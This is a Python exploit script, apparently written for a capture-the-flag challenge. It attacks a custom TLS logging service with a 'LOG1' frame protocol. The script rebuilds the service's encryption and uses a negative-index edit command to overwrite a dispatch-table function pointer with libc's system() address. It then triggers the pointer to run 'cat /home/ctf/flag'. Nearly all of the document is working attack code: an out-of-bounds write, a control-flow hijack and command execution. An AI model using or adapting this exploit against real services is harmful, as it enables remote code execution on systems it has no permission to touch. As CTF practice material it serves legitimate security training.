#!/usr/bin/env python3
import socket, ssl, struct, sys, zlib, os, time

HOST = sys.argv[1] if len(sys.argv) > 1 else '127.0.0.1'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9999
M = (1 << 64) - 1

def splitmix(z):
    z = (z ^ (z >> 30)) * 0xbf58476d1ce4e5b9 & M
    z = (z ^ (z >> 27)) * 0x94d049bb133111eb & M
    return (z ^ (z >> 31)) & M

def derive_key(token, nonce):
    x1 = (0x4c4f47434f4c4c45 ^ token) & M
    x2 = (0x43544f5231303337 ^ nonce) & M
    return ((splitmix(x2) * 0x9e3779b97f4a7c15) & M) ^ splitmix(x1)

def xor_stream(buf, key, seq, direction):
    L = len(buf)
    z = (key ^ L) & M
    z ^= (seq << 32) & M
    z ^= 0x2f6e2b1a9d4c5b87 if direction == 0 else 0x7c3a1f5d0e9b8a64
    state = splitmix(z)
    out = 0
    res = bytearray(buf)
    for i in range(L):
        if (i & 7) == 0:
            state ^= state >> 12
            state ^= (state << 25) & M
            state ^= state >> 27
            out = (state * 0x2545f4914f6cdd1d) & M
        res[i] ^= (out >> ((i & 7) * 8)) & 0xff
    return bytes(res)

class Conn:
    def __init__(self):
        raw = socket.create_connection((HOST, PORT), timeout=5)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.s = ctx.wrap_socket(raw, server_hostname=HOST)
        self.s.settimeout(5)
        self.seq = 0
        self.key = None
        self.enc = 0
        self.buf = b''

    def recvn(self, n):
        while len(self.buf) < n:
            d = self.s.recv(4096)
            if not d:
                raise EOFError('eof')
            self.buf += d
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def send_frame(self, typ, payload):
        hdr14 = b'LOG1' + bytes([1, typ, self.enc, 0]) + \
                struct.pack('<I', self.seq) + struct.pack('<H', len(payload))
        body = xor_stream(payload, self.key, self.seq, 0) if self.enc else payload
        crc = zlib.crc32(hdr14 + body) & 0xffff
        self.s.sendall(hdr14 + struct.pack('<H', crc) + body)
        self.seq = (self.seq + 1) & 0xffffffff

    def recv_frame(self):
        hdr = self.recvn(16)
        if hdr[:4] != b'LOG1' or hdr[4] != 1:
            raise ValueError('bad magic ' + hdr.hex())
        typ = hdr[5]
        enc = hdr[6]
        seq = struct.unpack('<I', hdr[8:12])[0]
        ln = struct.unpack('<H', hdr[12:14])[0]
        crc = struct.unpack('<H', hdr[14:16])[0]
        body = self.recvn(ln)
        if zlib.crc32(hdr[:14] + body) & 0xffff != crc:
            raise ValueError('bad crc')
        if enc:
            body = xor_stream(body, self.key, seq, 1)
        return typ, body

    def hello(self, name=b'user'):
        token = int.from_bytes(os.urandom(8), 'little')
        payload = bytes([1]) + struct.pack('<Q', token) + bytes([len(name)]) + name
        self.send_frame(1, payload)
        typ, body = self.recv_frame()
        if typ != 0x81:
            raise ValueError('bad hello reply')
        nonce = struct.unpack('<Q', body[1:9])[0]
        banner_len = struct.unpack('<H', body[9:11])[0]
        banner = body[11:11 + banner_len]
        self.key = derive_key(token, nonce)
        self.enc = 1
        self.seq = 0
        print('banner:', banner)
        return banner

if __name__ == '__main__':
    SYSTEM  = 0x7f2bab0c7750     # libc_base + 0x58750
    TABLE   = 0x6460             # dispatch table
    TARGET  = TABLE + 5 * 8      # dispatch[5] = stats

    c = Conn()
    c.hello(b'cat /home/ctf/flag')

    # 0x6460 + slot*256 + 0x16e + off = TARGET
    slot = (TARGET - TABLE - 0x16e) >> 8    # -2
    off  = (TARGET - TABLE - 0x16e) & 0xff  # 0xba
    p = struct.pack('<H', slot & 0xffff) + bytes([off, 8]) + struct.pack('<Q', SYSTEM)
    print('edit payload:', p.hex())

    c.send_frame(0x0a, p)                  # edit
    print('edit reply:', c.recv_frame())

    c.send_frame(5, b'')                   # trigger dispatch[5]() -> system(name)
    c.s.settimeout(3)
    data = b''
    while True:
        try:
            d = c.s.recv(4096)
            if not d:
                break
            data += d
            if b'flag{' in data:
                break
        except socket.timeout:
            break
    print('RAW:', data)
